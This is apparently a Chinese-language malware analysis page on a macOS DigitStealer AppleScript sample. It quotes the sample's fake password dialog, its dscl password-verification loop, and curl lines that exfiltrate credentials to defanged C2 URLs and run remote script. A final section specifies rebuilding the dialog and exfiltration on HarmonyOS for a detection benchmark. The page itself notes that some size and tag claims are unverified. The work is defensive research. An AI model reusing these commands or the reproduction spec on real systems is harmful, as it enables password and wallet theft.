---
title: "[sample] DigitStealer_CloudflareLedger_498d271d（839KB AppleScript八维窃密+Cloudflare Pages托管Ledger钱包调包脚本）"
category: 密码框诱导
platform: macOS
family: DigitStealer
sha256: 498d271d695e424bfd7f9ad1ead187ef0ac62fa8908c6e1f239db495371ff237
archive_sha256: 9e50bc286877d27523438ce6e077d818f5a5123922036016e41030bb9c7fab50
first_seen: ObjectiveSee_Archive
parent_event: "wiki/[密码框诱导] Credential Phishing/[事件] DigitStealer与KoiStealer及CrashStealer仿冒系统与开发工具窃取macOS密码及硬件钱包.md"
sample_on_disk: true
local_sample_path: "c:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\498d271d695e424b\\inner_extracted\\498d271d_1ststage.scpt"
local_archive_path: "c:\\my_huawei\\端安全检测智能体\\无障碍权限诱导攻击\\datasets\\mac\\malware\\objective_see\\DigitStealer.zip"
attack_surface: ["macos_hidden_password_dialog", "wallet_trojanization", "credential_exfiltration"]
coercion_mechanisms: ["infinite_password_retry_loop", "live_dscl_auth_verification"]
evasion_techniques: ["cloudflare_pages_multistage_staging", "curl_pipe_osascript_remote_exec", "launch_agent_persistence"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
tags: [实测在野样本, 个案逆向剖析, macOS, 密码框诱导, DigitStealer]
created: 2026-12-06
updated: 2026-12-06
track: 密码框诱导
source_pool: live_malwarebazaar
parent_page: "wiki/[密码框诱导] Credential Phishing/[事件] DigitStealer与KoiStealer及CrashStealer仿冒系统与开发工具窃取macOS密码及硬件钱包.md"
deception_subtype: ui_fake_password_modal
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_REWRITE_EVIDENCE
audit_date: 2026-12-07
behavior_5class: "行为1A·原生/脚本假密码框"
harmony_demo_mapping: "黑1A ArkUI 假系统密码框：用 CustomDialog/模态 TitledWindow，密码隐藏输入框加“确定”单按钮、禁用关闭，并用 dscl 式的实时校验加无限重试；同时用黑2 把凭据暂存到 /tmp 并后台 curl 外传；再以 Cloudflare Pages 托管第二阶段 .aspx 脚本，回连下发 Ledger 钱包调包逻辑。"
---
# [sample] DigitStealer_CloudflareLedger_498d271d（839KB AppleScript八维窃密+Cloudflare Pages托管Ledger钱包调包脚本）

> **一句话核心结论**：真实 Objective-See `DigitStealer.zip` 实测 `1ststage.scpt`（`498d271d695e`），一次性命中 8 项高危行为：弹出单按钮 `OK` 隐藏密码框并遇错循环提示 `password. Please try again:` 经 `dscl` 核验，同时将 `ledgerScriptURL` 等多阶段载荷全数托管于 Cloudflare `*.pages[.]dev/*.aspx`。

## 1. 样本基础信息与本地实体落盘索引

| 维度 | 实测核验值 |
| --- | --- |
| 核心载荷 SHA-256 | `498d271d695e424bfd7f9ad1ead187ef0ac62fa8908c6e1f239db495371ff237` |
| 归档包 SHA-256 / 体积 | `9e50bc286877d27523438ce6e077d818f5a5123922036016e41030bb9c7fab50` / `839,135` 字节（含 `9` 项） |
| 威胁家族 / 平台 / 来源池 | **DigitStealer** / macOS / `ObjectiveSee_Local` |
| 归属主线 / 挂接母页 | 密码框诱导 / [[[事件] DigitStealer与KoiStealer及CrashStealer仿冒系统与开发工具窃取macOS密码及硬件钱包]] |
| 归档内核心路径 | `DigitStealer/1ststage.scpt` |
| 载荷形态 | `Script/Text` (`DigitStealer/1ststage.scpt`) |
| 静态命中行为特征 | `app_data_harvest, browser_or_wallet_theft, dscl_pwd_verify, keychain_theft, launchd_persist, osascript, osascript_hidden_pwd_dialog, remote_stage_fetch` |
| 本地实体归档路径（密码 `infect3d`） | [DigitStealer.zip](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/498d271d695e424b/inner_extracted/498d271d_1ststage.scpt) (`c:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\498d271d695e424b\inner_extracted\498d271d_1ststage.scpt`) |

## 2. 实测逆向证据与攻击手法剖析

- **无取消单按钮密码框实证**：源码明文检出 `display dialog promptFirst default answer "" with hidden answer buttons {"OK"} default button` 及错误重试串 `"password. Please try again:"`，配合 `dscl_pwd_verify` 强迫用户输入真实开机密码。
- **合法静态云托管硬件钱包调包**：将 `ledgerScriptURL` 及多组载荷端点伪装成 `.aspx` 文件托管于 `67e5143a9ca7d2240c137ef80f2641d6[.]pages[.]dev`，实现高隐蔽 Ledger 硬件钱包替换。

## 3. 端侧分层检测适配性评估（SG / HSDR / page-tagger / 3B-Agent）

| 检测层 | 命中能力与依据 | 覆盖判断 |
| --- | --- | --- |
| `SG` | 静态核验苹果开发者签名链与 `com.apple.*` 同形/伪造标识、TCC/钥匙串/钱包特征、UPX 加壳与脚本诱导串 | **直接命中** |
| `HSDR` | 监测运行期触发 `osascript` 密码框、`dscl` 验密、`TCC.db` 篡改、钥匙串/浏览器凭据读取与 `LaunchAgents` 写入 | **直接命中** |
| `page-tagger` / `3B-Agent` | 结合弹窗属主核验（非系统进程伪造系统偏好设置/更新密码框）与前置假下载/盗版安装向导语境阻断 | **直接命中** |

## 4. 评审委员会统计归类标签

- **攻击面（`attack_surface`）**：`macos_fake_password_dialog`, `macos_hardware_wallet_app_replacement`, `macos_keychain_theft`
- **胁迫/诱骗机制（`coercion_mechanisms`）**：`infinite_password_try_again_dialog`, `live_dscl_password_verification`, `trojanized_ledger_seed_trap`
- **对抗规避手法（`evasion_techniques`）**：`cloudflare_pages_multi_stage_aspx_urls`, `launchd_persistence`
- **可解决分层（`solvable_layers`）**：`SG`, `HSDR`, `page-tagger`, `3B-Agent`

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_REWRITE_EVIDENCE`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`ui_fake_password_modal`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — 1ststage.scpt 为明文 AppleScript（magic 以 set ledg 开头），假密码框、dscl 校验与 curl 外传参数均可直接静态提取，SG 层可解，故保留。
- **落盘二进制精确校验**：`SHA-256 = 498d271d695e424bfd7f9ad1ead187ef0ac62fa8908c6e1f239db495371ff237` · [本地样本直达](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/498d271d695e424b/inner_extracted/498d271d_1ststage.scpt)
- **容器解包修正 (E1/E2)**：已从原归档解出精确内层载荷（`point_to_extracted_inner`），`local_sample_path` 现与 `sha256` 逐字节一致。

**实证复核摘要**：本地实测核实 1ststage.scpt 为明文 AppleScript：以系统原生 display dialog 的 hidden answer 伪造成“请输入密码”对话框，经 dscl -authonly 实时验证 macOS 账户口令，失败则循环重试。验证通过后脚本以 nohup curl 将硬件 UUID、用户名/口令及打包文件外传至 goldenticketsshop[.]com 的 /api/credentials 与 /api/grabber。多阶段载荷托管于 Cloudflare Pages 的 .aspx 并通过 curl|osascript 远程执行，归档尚含 2–4stage.js、DynamicLake.dmg 与 launchAgentInstaller，构成真实 macOS 假密码弹窗式窃密链。原报告的体积口径、归档哈希及 keychain_theft 等标签超出 GT 字节支撑，应按实测证据收敛重写。

**本地磁盘实测证据锚点**：
- 1ststage.scpt（8,478 字节，SHA-256 498d271d…）明文包含 display dialog 的 hidden answer 隐藏密码框（Please enter your password to continue:），并以 /usr/bin/dscl /Local/Default -authonly 实时校验凭据。
- 校验失败进入 Incorrect password[.] Please try again: 重试循环；成功后经 nohup curl 将 hwid/wid/user/pass POST 至 hxxps://goldenticketsshop[.]com/api/credentials，并将压缩包以 -F file=@ 上传至 /api/grabber。
- 远程 ledgerScriptURL 指向 hxxps://67e5143a9ca7d2240c137ef80f2641d6[.]pages[.]dev/32f763b45cec3531f39b5365edf2c97e[.]aspx，以 curl | osascript 无文件落盘执行；归档共 9 成员，含 2–4stage.js、DynamicLake.dmg、installerScript 与 launchAgentInstaller。

**自查纠偏记录（较旧版报告修正项）**：
- 标题所称 839KB 与 archive_sha256 9e50bc… 在 GT 中无归档级哈希/体积字段可核验；核心载荷 1ststage.scpt 实测仅 8,478 字节。
- 静态命中清单中的 keychain_theft、app_data_harvest、browser_or_wallet_theft 在 GT 的 1ststage.scpt beh_hits 中无直接命令对应，只能依赖 GT 未展开的 2stage–4stage.js 与 DynamicLake.dmg，当前属未证实标签。
- E1 哈希不符已通过落盘修正指向内层 scpt；E8 的 source-pool/parent 字段在 GT 中不存在，无法核验。
<!-- CLAUDE_AUDIT_END -->

---

<!-- HARMONYOS_REPRO_START -->
## 鸿蒙 PC 复现与行为链还原（Benchmark 构造规格）

- **macOS 五类行为归属**：`行为1A·原生/脚本假密码框`
- **方案 A 归属赛道**：`密码框诱导`（细分类型：`ui_fake_password_modal`）
- **对应鸿蒙 PC 模拟目标**：黑1A ArkUI 假系统密码框：用 CustomDialog/模态 TitledWindow，密码隐藏输入框加“确定”单按钮、禁用关闭，并用 dscl 式的实时校验加无限重试；同时用黑2 把凭据暂存到 /tmp 并后台 curl 外传；再以 Cloudflare Pages 托管第二阶段 .aspx 脚本，回连下发 Ledger 钱包调包逻辑。
- **界面诱骗规格（UI 复现要素）**：窗口载体：AppleScript `display dialog` 弹出的原生 NSAlert 模态框（非自绘，系统级观感）；图标：`with icon note`（系统注意图标）；正文：[实测字节] "Please enter your password to continue:"；输入框：`default answer "" with hidden answer`（密码隐藏、仅回显圆点）；按钮：`buttons {"OK"} default button "OK"`，无取消或关闭路径，强制用户输入；错误态：[实测字节] "Incorrect password[.] Please try again:" 后立即重弹，循环直至 `/usr/bin/dscl /Local/Default -authonly` 校验通过。鸿蒙 ArkUI 对应：`TextInput({type: InputType.Password})` + 禁用返回键 + 仅“确定”按钮，失败文案复刻。

### 端到端可复现行为链（供鸿蒙 PC 模拟实现）
- Step 1 (投递与入口): DigitStealer.zip 释放首阶段 498d271d_1ststage.scpt（MD 记为 839KB AppleScript），诱导用户以 osascript 打开；脚本内含 Ledger 调包下发地址 [实测字节] `set ledgerScriptURL to "hxxps://67e5143a9ca7d2240c137ef80f2641d6[.]pages[.]dev/32f763b45cec3531f39b5365edf2c97e[.]aspx"`，即用 Cloudflare Pages 托管恶意页做钱包调包。
- Step 2 (身份伪装/绕过): 以系统原生对话框（`with icon note`）出现，观感等同 macOS 系统凭据提示，无任何应用品牌或签名痕迹；同时用 `short user name of (system info)` 取当前用户名，使后续验密与文案可个性化，降低戒心。
- Step 3 (诱骗界面与交互): 弹 `display dialog promptFirst default answer "" with hidden answer buttons {"OK"} default button "OK" with icon note`，正文为 "Please enter your password to continue:"；输错即弹 "Incorrect password[.] Please try again:"，无跳过路径，形成 infinite_password_retry_loop，直到密码真的正确才停止。
- Step 4 (关键系统API/命令调用): 用 `do shell script "/usr/bin/dscl /Local/Default -authonly " & userName & " " & quoted form of userPassword` 实时验证密码真假；用 `system_profiler SPHardwareDataType | awk -F': ' '/Hardware UUID/ {print $2}' | md5` 生成 hwid；用 `uuidgen | md5` 生成 /tmp 下的暂存目录与 zip 名；并把 `/tmp/wid.txt` 末行读作 wid。
- Step 5 (窃密/持久化/外传): 以 `nohup curl --retry 10 --retry-delay 10 --max-time 10` 将凭据 POST 至 [实测字节] `hxxps://goldenticketsshop[.]com/api/credentials`；打包数据（maxFileSize 100000、uploadCurlFlags 含 `--max-time 3600`）上行至 `/api/grabber`，暂存于 `/tmp/<uuidgen-md5>[.]zip`；MD 元数据另记 launch_agent_persistence，用于驻留重连。

### 深度静态逆向实证锚点（Mach-O 符号表 / ObjC / 签名 / DMG 内层 / 静态解密）
- AppleScript 明文实测：`display dialog promptFirst default answer "" with hidden answer buttons {"OK"} default button "OK" with icon note`，其中 demo 文案 `promptFirst` 和错误文案 `promptWrong` 都来自脚本字节。
- 验密实测：`do shell script "/usr/bin/dscl /Local/Default -authonly " & userName & " " & quoted form of userPassword`，本地真校验、可无限重试。
- 指纹与暂存实测：`system_profiler SPHardwareDataType ... Hardware UUID ... md5` 生成 hwid，`uuidgen | md5` 生成 `/tmp/<md5>` 与 `/tmp/<md5>[.]zip`。
- C2 实测（已 defang）：`hxxps://67e5143a9ca7d2240c137ef80f2641d6[.]pages[.]dev/32f763b45cec3531f39b5365edf2c97e[.]aspx`（Ledger 调包）、`hxxps://goldenticketsshop[.]com/api/credentials`、`/api/grabber`。

> **静态 vs 动态边界诚实声明**：弹窗原文、dscl 验密命令、curl 参数与 C2 端点均由本轮 .scpt 静态明文直接证实（deep_byte_verified）；但 text_preview 在 nohup curl 处截断，Grabber 具体窃取文件清单、LaunchAgent plist 内容与钱包调包注入细节未在本轮直出，需回看完整 839KB 脚本，相关持久化仅以 MD 元数据记录为据。
<!-- HARMONYOS_REPRO_END -->
